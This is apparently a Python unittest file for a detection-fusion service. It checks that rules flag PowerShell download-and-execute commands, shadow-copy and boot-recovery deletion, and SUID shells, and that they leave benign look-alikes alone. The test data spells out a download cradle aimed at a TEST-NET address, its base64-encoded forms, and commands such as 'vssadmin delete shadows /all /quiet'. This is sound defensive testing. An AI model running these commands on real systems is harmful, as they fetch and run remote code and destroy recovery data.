"""Content rules over detection rows (services/fusion/rules_detections.py, mapper SUID).

A rule NAME is not evidence; what the command does is. Each rule here has an attack
row that must be caught and a benign look-alike that must not be (or lands lower):

  MR-1  PowerShell that fetches and runs code, plain or base64/-EncodedCommand.
  MR-2  Commands that destroy recovery (shadow copies, backup catalogue, boot recovery).
  MR-4  A SUID shell or interpreter, in /usr/bin too.

Synthetic hosts, users and addresses only (TEST-NET, example names).
"""
import base64
import gzip
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate, rules_detections as R  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402

HAY = "Windows.Hayabusa.Rules"
PSR = "DetectRaptor.Windows.Detection.Powershell.PSReadline"
SUID = "Linux.Sys.SUID"


def enc(script):
    return base64.b64encode(script.encode("utf-16le")).decode()


def hay(title, cmd, *, host="WS01", ts="2026-03-02T10:00:00Z", level="medium", parent=""):
    det = f"Cmdline: {cmd} ¦ Proc: C:\\Windows\\System32\\cmd.exe ¦ User: LAB\\alice"
    if parent:
        det += f" ¦ ParentCmdline: {parent}"
    return {"Title": title, "Level": level, "Channel": "Sec", "EID": 4688, "Computer": host,
            "Timestamp": ts, "Details": det, "_hostname": host, "_client_id": f"C.{host}"}


def fuse(data, floor="medium"):
    ents, rels = map_agentic(data, run_id="r1")
    g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity=floor)
    return [f for f in g.findings if f.kind != "cross_host"]


def titled(fs, text):
    return [f for f in fs if text in f.title]


CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


class DownloadExecute(unittest.TestCase):
    def test_encoded_cradle_is_high_and_says_it_decodes(self):
        fs = fuse({HAY: [hay("Suspicious Encoded PowerShell", f"{PS} -nop -w hidden -enc {enc(CRADLE)}")]})
        hit = titled(fs, "PowerShell decodes to download-and-execute")
        self.assertEqual(len(hit), 1, [f.title for f in fs])
        self.assertEqual(hit[0].severity, "high")
        self.assertIn("T1027", hit[0].mitre)
        self.assertIn("DownloadString", hit[0].summary)

    def test_monitoring_agent_encoded_command_is_not_a_cradle(self):
        benign = "[Console]::OutputEncoding=[Text.Encoding]::UTF8; Get-Service | ConvertTo-Json"
        fs = fuse({HAY: [hay("Suspicious Encoded PowerShell", f"{PS} -NoProfile -EncodedCommand {enc(benign)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_nested_encoding_and_iex_outside_the_blob(self):
        inner = f"{PS} -e {enc(CRADLE)}"
        fs = fuse({HAY: [hay("Encoded PowerShell", f"{PS} -ec {enc(inner)}", host="WS02")]})
        self.assertEqual(len(titled(fs, "decodes to download-and-execute")), 1)
        b64 = base64.b64encode(b"(New-Object Net.WebClient).DownloadString('http://203.0.113.9/x')").decode()
        cmd = f"{PS} -c \"iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64}')))\""
        fs = fuse({HAY: [hay("Base64 In Command Line", cmd, host="WS03")]})
        self.assertEqual(len(titled(fs, "decodes to download-and-execute")), 1, [f.title for f in fs])

    def test_a_row_already_shown_is_raised_in_place_not_repeated(self):
        cmd = f"{PS} -enc {enc(CRADLE)}"
        fs = fuse({HAY: [hay("PowerShell Base64 Encoded IEX Cmdlet", cmd, level="high")]})
        hit = titled(fs, "download-and-execute")
        self.assertEqual(len(hit), 1, [f.title for f in fs])
        self.assertIn("SIGMA: PowerShell Base64 Encoded IEX Cmdlet", hit[0].title)

    def test_parent_command_line_does_not_make_the_child_a_cradle(self):
        fs = fuse({HAY: [hay("Whoami Execution", "whoami /priv", parent=f"{PS} -enc {enc(CRADLE)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_history_line_plain_cradle_vs_installer_download(self):
        def row(line, n):
            return {"Line": line, "LineNum": n, "Username": "alice", "RuleName": "T1059.001-PowerShell Web Request",
                    "FileInfo": {"Mtime": "2026-03-02T11:00:00Z"}, "_hostname": "WS04", "_client_id": "C.WS04"}
        fs = fuse({PSR: [row(CRADLE, 1)]})
        hit = titled(fs, "PowerShell download-and-execute")
        self.assertTrue(hit and all(f.severity == "high" for f in hit), [(f.title, f.severity) for f in fs])
        self.assertNotIn("decodes", hit[0].title)
        fs = fuse({PSR: [row("Invoke-WebRequest https://downloads.example.com/agent.msi -OutFile agent.msi", 2)]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_far_apart_words_in_a_long_script_are_not_a_cradle(self):
        script = "Invoke-Expression $cfg\n" + ("# padding line\n" * 60) + "$wc = New-Object Net.WebClient"
        fs = fuse({HAY: [hay("Suspicious PowerShell", f"{PS} -enc {enc(script)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_fleet_routine_is_medium_a_one_day_push_stays_high(self):
        hosts = [f"PC{i:02d}" for i in range(12)]
        cmd = f"{PS} -enc {enc(CRADLE)}"
        filler = [hay("Other Rule", "notepad.exe", host=h) for h in hosts]
        routine = [hay("Encoded PowerShell", cmd, host=h, ts=f"2026-03-0{d}T09:00:00Z")
                   for h in hosts[:8] for d in (2, 4, 6)]
        fs = titled(fuse({HAY: filler + routine}), "download-and-execute")
        self.assertTrue(fs and all(f.severity == "medium" for f in fs), [(f.title, f.severity) for f in fs])
        push = [hay("Encoded PowerShell", cmd, host=h) for h in hosts[:8]]
        fs = titled(fuse({HAY: filler + push}), "download-and-execute")
        self.assertTrue(fs and all(f.severity == "high" for f in fs))

    def test_compressed_blob_is_capped(self):
        bomb = base64.b64encode(gzip.compress(b"A" * (20 * 1024 * 1024))).decode()
        out = R._expand(f"iex (New-Object IO.Compression.GzipStream ... FromBase64String('{bomb}'))")
        self.assertLess(len(out), 200 * 1024)


class RecoveryInhibition(unittest.TestCase):
    def test_shadow_delete_is_high(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin.exe delete shadows /all /quiet")]})
        hit = titled(fs, "Recovery-inhibiting command")
        self.assertEqual([f.severity for f in hit], ["high"], [f.title for f in fs])
        self.assertIn("T1490", hit[0].mitre)

    def test_two_acts_from_two_records_within_an_hour_is_critical(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /all /quiet"),
                         hay("Boot Configuration Tampering", "bcdedit /set {default} recoveryenabled No",
                             ts="2026-03-02T10:20:00Z")]})
        self.assertIn("critical", [f.severity for f in titled(fs, "Recovery-inhibiting command")])

    def test_one_command_line_naming_both_is_one_signal(self):
        cmd = "cmd /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no"
        fs = fuse({HAY: [hay("Shadow Copies Deletion", cmd)]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting command")], ["high"])

    def test_two_acts_hours_apart_are_not_critical(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /all /quiet"),
                         hay("Backup Catalog Deleted", "wbadmin delete catalog -quiet", ts="2026-03-02T14:00:00Z")]})
        sevs = [f.severity for f in titled(fs, "Recovery-inhibiting command")]
        self.assertEqual(sorted(sevs), ["high", "high"])

    def test_backup_housekeeping_is_not_raised(self):
        rows = [hay("Shadow Copy Activity", c, ts=f"2026-03-02T1{i}:00:00Z") for i, c in enumerate((
            "vssadmin create shadow /for=C:",
            "vssadmin list shadows",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=UNBOUNDED",
            "wbadmin start backup -backupTarget:E: -include:C: -quiet"))]
        self.assertEqual(titled(fuse({HAY: rows}), "Recovery-inhibiting"), [])
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /for=C: /oldest /quiet")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["medium"])

    def test_tiny_shadow_storage_and_encoded_delete_are_high(self):
        fs = fuse({HAY: [hay("Shadow Storage Resize", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["high"])
        fs = fuse({HAY: [hay("Encoded PowerShell", f"{PS} -enc {enc('vssadmin delete shadows /all /quiet')}",
                             host="WS09")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["high"])


class SuidShell(unittest.TestCase):
    def row(self, path, host="lnx01", day=2):
        return {"OSPath": path, "Mtime": f"2026-03-{day:02d}T10:00:00Z", "_hostname": host, "_client_id": f"C.{host}"}

    def test_suid_shell_in_usr_bin_is_high(self):
        fs = fuse({SUID: [self.row("/usr/bin/bash"), self.row("/usr/bin/python3.11", day=9)]})
        hit = titled(fs, "SUID shell or interpreter")
        self.assertEqual(len(hit), 2, [f.title for f in fs])
        self.assertTrue(all(f.severity == "high" and "T1548.001" in f.mitre for f in hit))

    def test_stock_suid_set_stays_quiet(self):
        fs = fuse({SUID: [self.row(p) for p in ("/usr/bin/sudo", "/usr/bin/passwd", "/usr/bin/su",
                                                "/usr/bin/mount", "/bin/ping", "/usr/bin/bashbug")]})
        self.assertEqual(titled(fs, "SUID"), [])


if __name__ == "__main__":
    unittest.main()
